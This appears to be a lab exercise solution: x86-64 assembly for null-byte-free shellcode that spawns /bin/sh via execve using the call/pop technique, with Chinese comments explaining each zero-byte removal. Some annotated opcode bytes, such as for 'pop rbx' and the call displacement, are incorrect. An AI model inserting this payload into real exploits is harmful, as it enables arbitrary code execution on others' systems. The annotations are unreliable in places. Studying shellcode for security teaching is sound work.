; mysh64_z.s —— Task 2.b：消除 mysh64.s 中的全部 0 字节
; 取址方式仍是方法一（call/pop），数据放在代码段。
; 每个 0 字节的消除手法见行内注释。
section .text
  global _start
_start:
  jmp short two           ; eb 1d       : 不涉及 0
one:
  pop rbx                 ; 53          : rbx = &"/bin/sh"（call 压入的返回地址）
  mov [rbx+8], rbx        ; 48 89 5b 08 : argv[0] = &"/bin/sh"
  xor rax, rax            ; 48 31 c0    : 代替 mov rax, 0x00（原写法有 4 个 0）
  mov [rbx+16], rax       ; 48 89 43 10 : argv[1] = 0
  mov [rbx+7], al         ; 88 43 07    : 把字符串结尾的 0xFF 改成 0x00
                          ;               原 db '/bin/sh', 0x00 会引入 1 个 0 字节
  mov rdi, rbx            ; 48 89 df    : rdi = &"/bin/sh"
  lea rsi, [rbx+8]        ; 48 8d 73 08 : rsi = &argv[0]
  xor rdx, rdx            ; 48 31 d2    : 代替 mov rdx, 0x00（原写法有 4 个 0）
  mov al, 59              ; b0 3b       : 代替 mov rax, 59（原写法有 4 个 0）
  syscall                 ; 0f 05
two:
  call one                ; e8 c5 ff ff ff : 负位移，字节为 0xFF 不是 0x00
  db '/bin/sh', 0xFF      ; 0xFF 占位，运行时由 mov [rbx+7], al 改成 0
  db 'AAAAAAAA'           ; argv[0] 占位（运行时被覆盖为地址）
  db 'BBBBBBBB'           ; argv[1] 占位（运行时被覆盖为 0）
